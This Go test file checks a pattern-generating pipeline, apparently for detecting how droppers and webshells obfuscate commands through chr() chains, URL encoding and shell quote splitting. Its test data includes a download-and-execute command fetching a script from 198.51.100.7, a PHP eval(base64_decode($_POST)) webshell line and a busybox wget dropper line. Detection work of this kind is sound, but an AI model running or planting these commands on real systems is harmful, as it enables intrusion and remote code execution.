package pipeline

import (
	"bytes"
	"strings"
	"testing"
)

// The forms a dropper or a webshell writes a command in. Each expected value was made by
// the language itself, from the string, and not by this package:
//
//	perl -e 'print join(".", map { "chr(".ord($_).")" } split //, "/bin/busybox")'
//	python3 -c "print('+'.join('chr(%d)' % ord(c) for c in '/bin/busybox'))"
//	python3 -c "from urllib.parse import quote; print(quote(s, safe=''))"
//	node -e 'console.log(encodeURIComponent(s))'
//
// and Perl and Python evaluate the first two back to /bin/busybox.
func TestScriptForms(t *testing.T) {
	const shell = "wget http://198.51.100.7/a.sh; chmod +x a.sh"
	const php = `eval(base64_decode($_POST["c"]))`
	for _, c := range []struct{ text, in, want string }{
		{"chr", "/bin/busybox", "chr(47).chr(98).chr(105).chr(110).chr(47).chr(98).chr(117).chr(115).chr(121).chr(98).chr(111).chr(120)"},
		{"chr(spaces=true)", "/bin/sh", "chr(47) . chr(98) . chr(105) . chr(110) . chr(47) . chr(115) . chr(104)"},
		{"chr(op=plus)", "/bin/busybox", "chr(47)+chr(98)+chr(105)+chr(110)+chr(47)+chr(98)+chr(117)+chr(115)+chr(121)+chr(98)+chr(111)+chr(120)"},
		{"chr(op=plus,spaces=true)", "/bin/sh", "chr(47) + chr(98) + chr(105) + chr(110) + chr(47) + chr(115) + chr(104)"},
		// RFC 3986: everything but the unreserved characters, which is Python's quote.
		{"url(mode=reserved)", "/bin/busybox", "%2Fbin%2Fbusybox"},
		{"url(mode=reserved)", "/bin/sh -c 'id'", "%2Fbin%2Fsh%20-c%20%27id%27"},
		{"url(mode=reserved)", shell, "wget%20http%3A%2F%2F198.51.100.7%2Fa.sh%3B%20chmod%20%2Bx%20a.sh"},
		{"url(mode=reserved)", php, "eval%28base64_decode%28%24_POST%5B%22c%22%5D%29%29"},
		{"url(mode=reserved)", "a~b_c.d-e!f*g", "a~b_c.d-e%21f%2Ag"},
		// encodeURIComponent leaves !*'() too.
		{"url(mode=component)", "/bin/sh -c 'id'", "%2Fbin%2Fsh%20-c%20'id'"},
		{"url(mode=component)", shell, "wget%20http%3A%2F%2F198.51.100.7%2Fa.sh%3B%20chmod%20%2Bx%20a.sh"},
		{"url(mode=component)", php, "eval(base64_decode(%24_POST%5B%22c%22%5D))"},
		// The shell removes the quotes: sh -c "printf %s bus''ybox" prints busybox.
		{"shquote", "busybox", "bus''ybox"},
		{"shquote(quote=dq)", "busybox", `bus""ybox`},
		{"shquote", "/bin/busybox", "/bin/b''usybox"},
	} {
		if vs := values(t, c.text, []byte(c.in)); len(vs) != 1 || string(vs[0]) != c.want {
			t.Errorf("%s of %q = %q, want %q", c.text, c.in, vs, c.want)
		}
	}

	// A value with nothing to encode is the value itself, and is no pattern.
	for _, text := range []string{"url(mode=reserved)", "url(mode=component)", "url(mode=reserved) | nocase"} {
		pl, err := Resolve(text)
		if err != nil {
			t.Fatal(err)
		}
		if outs, ds := pl.Run([]byte("VirtualAlloc")); len(outs) != 0 || len(ds) != 1 || ds[0].Code != "pipeline/unchanged" {
			t.Errorf("%s of a word with nothing to encode: %d patterns, %v", text, len(outs), ds)
		}
	}
}

// at=every is one pattern for each place between two characters, so a word split anywhere
// is found: the line a dropper runs holds one of them, and at=half finds it only when the
// word was cut in the middle.
func TestShellQuoteAtEveryPlace(t *testing.T) {
	const line = "cd /tmp; /bin/bus''ybox wget http://198.51.100.7/a\n"
	every := values(t, "shquote(at=every)", []byte("/bin/busybox"))
	if len(every) != len("/bin/busybox")-1 {
		t.Fatalf("%d patterns for a 12-character string, want 11", len(every))
	}
	found := 0
	for i, v := range every {
		// Each is the string with '' after its first i+1 characters, and nothing else.
		if want := "/bin/busybox"[:i+1] + "''" + "/bin/busybox"[i+1:]; string(v) != want {
			t.Errorf("place %d = %q, want %q", i+1, v, want)
		}
		if strings.ReplaceAll(string(v), "''", "") != "/bin/busybox" {
			t.Errorf("%q is not the string once the quotes are removed", v)
		}
		if bytes.Contains([]byte(line), v) {
			found++
		}
	}
	if found != 1 {
		t.Errorf("%d patterns are in the line, want 1", found)
	}
	if half := values(t, "shquote", []byte("/bin/busybox")); bytes.Contains([]byte(line), half[0]) {
		t.Errorf("at=half (%q) is in a line split after the eighth character", half[0])
	}
	if half := values(t, "shquote", []byte("busybox")); !bytes.Contains([]byte(line), half[0]) {
		t.Errorf("at=half of the applet's name (%q) is not in the line", half[0])
	}
	// Double quotes do the same.
	if dq := values(t, `shquote(quote=dq,at=every)`, []byte("wget")); len(dq) != 3 || string(dq[0]) != `w""get` || string(dq[2]) != `wge""t` {
		t.Errorf("shquote(quote=dq,at=every) of wget = %q", dq)
	}
}
